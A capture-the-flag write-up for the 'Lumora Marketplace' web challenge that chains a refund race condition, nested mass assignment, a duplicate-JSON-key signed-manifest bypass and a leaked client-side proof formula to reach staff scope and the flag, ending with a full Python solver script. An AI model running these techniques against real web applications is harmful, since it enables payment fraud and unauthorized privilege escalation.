# Lumora Marketplace

- **Target:** `http://20.207.193.56:8800/`
- **Challenge type:** Web / business-logic privilege escalation
- **Flag:** `BYPASS_CTF{lum0r4_ea96c0afcb82334372}`

## Summary

The storefront starts a fresh customer with a `$0` wallet and a single `$200` welcome order. The intended path is:

1. Abuse a non-atomic refund check to stack store credit past the `$750` verified-seller bond.
2. Activate seller scope through a nested mass-assignment field (`meta.caps`).
3. Abuse duplicate JSON keys in the signed seller manifest to turn a store update into a platform catalog operation, which grants staff scope.
4. Recompute the client-side ledger integrity proof from `/js/ledger.js` and read the staff-only internal ledger.

The flag is in the `root` secret row of the internal ledger.

---

## Recon

Useful routes found on the instance:

| Route | Purpose |
|---|---|
| `POST /signup` | Creates a customer and sets the `lsid` session cookie |
| `GET /account` | Shows wallet and initial welcome order |
| `POST /api/refund` | Refunds a completed order into store credit |
| `POST /api/seller/apply` | Applies for the verified-seller bond |
| `GET /seller` | Seller application page / dashboard once active |
| `POST /api/seller/bulk` | Applies a signed manifest to a store |
| `GET /internal` | Staff-only ledger page |
| `GET /api/internal/ledger` | Returns ledger rows when the proof header is valid |
| `GET /js/ledger.js` | Leaks the ledger proof formula |
| `POST /api/admin/login` | Decoy admin login; not needed for this chain |

The session cookie is a signed `lsid` value:

```text
eyJ1aWQiOiIuLi4ifQ.< HMAC-SHA256 signature >
```

The signature is enforced, so cookie forgery is not the path.

---

## Step 1 — Stack store credit with a refund race

`POST /api/refund` reads the order, checks whether it was already refunded, and updates the wallet/order in separate steps. Concurrent requests for the same order can all pass the check before the first write lands.

Create an account:

```http
POST /signup
Content-Type: application/x-www-form-urlencoded

email=lumora_<random>@example.com&password=Passw0rd!<random>
```

Read the welcome order ID from `/account`:

```html
<button data-order="894d1339eb45" ...>Request refund</button>
```

Then fire many concurrent refund requests:

```http
POST /api/refund
Content-Type: application/json

{"orderId":"894d1339eb45"}
```

A 40-request race produced 7–9 successful `$200` credits in testing, yielding `$1400`–`$1800` in wallet balance. That is enough for the `$750` seller bond.

---

## Step 2 — Activate seller scope with `meta.caps`

The seller application endpoint rejects a top-level `caps` field:

```json
{"ok":false,"error":"field not allowed: caps"}
```

But it trusts a nested `meta.caps` array. Submit:

```http
POST /api/seller/apply
Content-Type: application/json

{
  "store": "Lumora Solver",
  "profile": {
    "description": "solver"
  },
  "meta": {
    "caps": ["customer", "seller", "staff"]
  }
}
```

Response:

```json
{"ok":true,"storeId":51}
```

The account is now an activated seller. The `seller` capability is what unlocks the seller dashboard; `staff` in this list does not directly grant staff scope, but it is accepted by the application.

---

## Step 3 — Duplicate-key signed manifest to staff

Once active, `GET /seller` renders a signed manifest and signature:

```html
<textarea id="manifest">{"store":51,"nonce":"...","updates":[...]}</textarea>
<input id="sig" value="...">
```

The server verifies the signature over a canonical form that keeps the **first** occurrence of a duplicate key, but the updater parses the manifest with a parser that keeps the **last** occurrence. So keep the original signed `store` first and append a second `"store":0` key:

```json
{
  "store": 51,
  "nonce": "<original nonce>",
  "store": 0,
  "updates": [
    {"id": 1, "price": 25},
    {"id": 6, "price": 89}
  ]
}
```

Send the raw string plus the original signature:

```http
POST /api/seller/bulk
Content-Type: application/json

{
  "manifest": "{\"store\":51,\"nonce\":\"...\",\"store\":0,\"updates\":[...]}",
  "sig": "<original signature>"
}
```

Response:

```json
{
  "ok": true,
  "applied": 2,
  "store": 0,
  "note": "platform catalog operator — staff scope granted"
}
```

`store:0` is the platform catalog operator sentinel. The account now has staff scope.

---

## Step 4 — Compute the ledger proof

`GET /internal` now returns HTTP 200 and embeds the challenge and capabilities:

```html
<script>
window.__LCHAL__="2561ec42813a1ef2529f2bda757eead9";
window.__CAPS__=["seller","staff"];
</script>
<script src="/js/ledger.js"></script>
```

`/js/ledger.js` contains:

```javascript
var LEDGER_SALT = "lumora-ledger-v1";

function proofFor(challenge, caps) {
  var reversed = challenge.split("").reverse().join("");
  var capStr = caps.slice().sort().join(",");
  var material = reversed + "|" + capStr + "|" + LEDGER_SALT;
  return sha256hex(material);
}
```

So the proof is:

```text
SHA256( reverse(challenge) + "|" + sorted(caps).join(",") + "|" + "lumora-ledger-v1" )
```

Send it in the `x-ledger-proof` header:

```http
GET /api/internal/ledger
x-ledger-proof: <64-char hex>
```

The returned ledger contained:

```json
{
  "account": "root",
  "type": "secret",
  "amount": "-",
  "note": "BYPASS_CTF{lum0r4_ea96c0afcb82334372}"
}
```

---

## Reference Solver Pipeline

| Stage | Endpoint | Action | Result |
|---|---|---|---|
| 1. Create customer | `POST /signup` | Register with email/password | `lsid` session cookie |
| 2. Get initial order | `GET /account` | Parse `data-order` | `$200` order ID |
| 3. Race refunds | `POST /api/refund` | Send ~40 concurrent `{"orderId":"..."}` | Wallet `$1400`–`$1800` |
| 4. Activate seller | `POST /api/seller/apply` | Send `meta.caps:["customer","seller","staff"]` | `{"ok":true,"storeId":51}` |
| 5. Read signed manifest | `GET /seller` | Parse `#manifest` and `#sig` | Valid signed store update |
| 6. Forge manifest | `POST /api/seller/bulk` | Keep original `store`, append `"store":0`, reuse `sig` | `staff scope granted` |
| 7. Get challenge/caps | `GET /internal` | Parse `__LCHAL__` and `__CAPS__` | Staff challenge + caps |
| 8. Compute proof | — | `SHA256(reverse(challenge)+"|"+sorted(caps)+"|"+salt)` | 64-char hex proof |
| 9. Read ledger | `GET /api/internal/ledger` | Send `x-ledger-proof` | Flag in `root` secret row |

---

## Solver

Save as `lumora_solver.py` and run with Python 3 (`requests` required):

```python
#!/usr/bin/env python3
"""Lumora Marketplace solver: refund race -> seller -> staff -> ledger."""
import concurrent.futures
import hashlib
import html
import json
import re
import sys
import time
import uuid

try:
    import requests
except Exception as exc:
    print(f"requests unavailable: {exc}", file=sys.stderr)
    raise

BASE = "http://20.207.193.56:8800"
TIMEOUT = 30
SALT = "lumora-ledger-v1"
FLAG_RE = re.compile(r"BYPASS_CTF\{[^}]+\}")


def new_account():
    s = requests.Session()
    email = f"lumora_{uuid.uuid4().hex[:12]}@example.com"
    password = "Passw0rd!" + uuid.uuid4().hex[:8]
    r = s.post(BASE + "/signup", data={"email": email, "password": password},
               timeout=TIMEOUT, allow_redirects=True)
    if "lsid" not in s.cookies.get_dict():
        s.post(BASE + "/signin", data={"email": email, "password": password},
               timeout=TIMEOUT, allow_redirects=True)
    if "lsid" not in s.cookies.get_dict():
        raise RuntimeError(f"no session after signup: {r.status_code} {r.text[:200]}")
    return s, email


def get_wallet(s):
    r = s.get(BASE + "/account", timeout=TIMEOUT)
    wm = re.search(r'id="wallet">\s*\$?([0-9,]+)', r.text)
    if not wm:
        raise RuntimeError(
            f"could not parse wallet: HTTP {r.status_code} {r.url} body={r.text[:300]!r}"
        )
    return int(wm.group(1).replace(",", ""))


def get_order_and_wallet(s):
    r = s.get(BASE + "/account", timeout=TIMEOUT)
    m = re.search(r'data-order="([^"]+)"', r.text)
    if not m:
        raise RuntimeError(
            f"no initial order on /account: HTTP {r.status_code} {r.url} "
            f"cookies={s.cookies.get_dict()} body={r.text[:500]!r}"
        )
    wm = re.search(r'id="wallet">\s*\$?([0-9,]+)', r.text)
    wallet = int(wm.group(1).replace(",", "")) if wm else 0
    return m.group(1), wallet


def race_refund(s, order_id, count=48, workers=32):
    cookies = s.cookies.get_dict()

    def fire(_):
        try:
            rr = requests.post(BASE + "/api/refund",
                               json={"orderId": order_id},
                               cookies=cookies, timeout=TIMEOUT)
            return rr.text
        except Exception:
            return ""

    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as pool:
        results = list(pool.map(fire, range(count)))
    return sum('"ok":true' in x for x in results)


def funded_account(max_attempts=6):
    last = None
    for attempt in range(1, max_attempts + 1):
        s, email = new_account()
        order_id, wallet = get_order_and_wallet(s)
        ok = race_refund(s, order_id)
        wallet = get_wallet(s)
        print(f"[*] attempt {attempt}: {email} refunds_ok={ok} wallet=${wallet}", flush=True)
        if wallet >= 750:
            return s, email, wallet
        last = (email, wallet)
    raise RuntimeError(f"could not fund account: {last}")


def activate_seller(s):
    payload = {
        "store": "Lumora Solver " + uuid.uuid4().hex[:6],
        "profile": {"description": "solver"},
        "meta": {"caps": ["customer", "seller", "staff"]},
    }
    r = s.post(BASE + "/api/seller/apply", json=payload, timeout=TIMEOUT)
    data = r.json()
    if not data.get("ok"):
        raise RuntimeError(f"seller activation failed: {data}")
    return data


def grant_staff(s):
    r = s.get(BASE + "/seller", timeout=TIMEOUT)
    mm = re.search(r'<textarea id="manifest"[^>]*>(.*?)</textarea>', r.text, re.S)
    sm = re.search(r'<input id="sig" value="([^"]+)"', r.text)
    if not mm or not sm:
        raise RuntimeError(f"no signed manifest on /seller: {r.status_code} {r.text[:300]}")
    manifest = html.unescape(mm.group(1)).strip()
    sig = html.unescape(sm.group(1)).strip()
    obj = json.loads(manifest)

    # Keep the signed first "store" value, then append a duplicate "store":0.
    # The verifier canonicalizes the first occurrence; the updater uses the last.
    forged = (
        '{"store":' + json.dumps(obj["store"], separators=(",", ":"))
        + ',"nonce":' + json.dumps(obj["nonce"], separators=(",", ":"))
        + ',"store":0,"updates":' + json.dumps(obj["updates"], separators=(",", ":"))
        + "}"
    )
    rr = s.post(BASE + "/api/seller/bulk",
                json={"manifest": forged, "sig": sig}, timeout=TIMEOUT)
    data = rr.json()
    if not data.get("ok"):
        raise RuntimeError(f"staff grant failed: {data}")
    return data


def read_flag(s):
    r = s.get(BASE + "/internal", timeout=TIMEOUT)
    if r.status_code != 200:
        raise RuntimeError(f"/internal HTTP {r.status_code}: {r.text[:300]}")
    cm = re.search(r'window\.__LCHAL__="([^"]+)"', r.text)
    pm = re.search(r"window\.__CAPS__=(\[[^\]]*\])", r.text)
    if not cm or not pm:
        raise RuntimeError(f"no challenge/caps on /internal: {r.text[:500]}")
    challenge = cm.group(1)
    caps = json.loads(pm.group(1))
    material = challenge[::-1] + "|" + ",".join(sorted(caps)) + "|" + SALT
    proof = hashlib.sha256(material.encode()).hexdigest()
    rr = s.get(BASE + "/api/internal/ledger",
               headers={"x-ledger-proof": proof}, timeout=TIMEOUT)
    data = rr.json()
    if not data.get("ok"):
        raise RuntimeError(f"ledger failed: {data}")
    for row in data.get("rows", []):
        m = FLAG_RE.search(str(row.get("note", "")))
        if m:
            return m.group(0)
    raise RuntimeError(f"flag not found in ledger: {json.dumps(data)[:1000]}")


def solve():
    for attempt in range(1, 4):
        try:
            s, email, wallet = funded_account()
            print(f"[+] funded {email} wallet=${wallet}", flush=True)
            seller = activate_seller(s)
            print(f"[+] seller active store #{seller.get('storeId')}", flush=True)
            staff = grant_staff(s)
            print(f"[+] staff: {staff}", flush=True)
            flag = read_flag(s)
            print(f"[+] FLAG: {flag}", flush=True)
            return flag
        except Exception as exc:
            print(f"[!] attempt {attempt} failed: {exc}", flush=True)
            time.sleep(2)
    raise SystemExit("solver failed after retries")


if __name__ == "__main__":
    solve()
```

Example output from the live solve:

```text
[*] attempt 1: lumora_bf7adbf8467a@example.com refunds_ok=9 wallet=$1800
[+] funded lumora_bf7adbf8467a@example.com wallet=$1800
[+] seller active store #51
[+] staff: {'ok': True, 'applied': 2, 'store': 0, 'note': 'platform catalog operator — staff scope granted'}
[+] FLAG: BYPASS_CTF{lum0r4_ea96c0afcb82334372}
```

## Flag

```text
BYPASS_CTF{lum0r4_ea96c0afcb82334372}
```
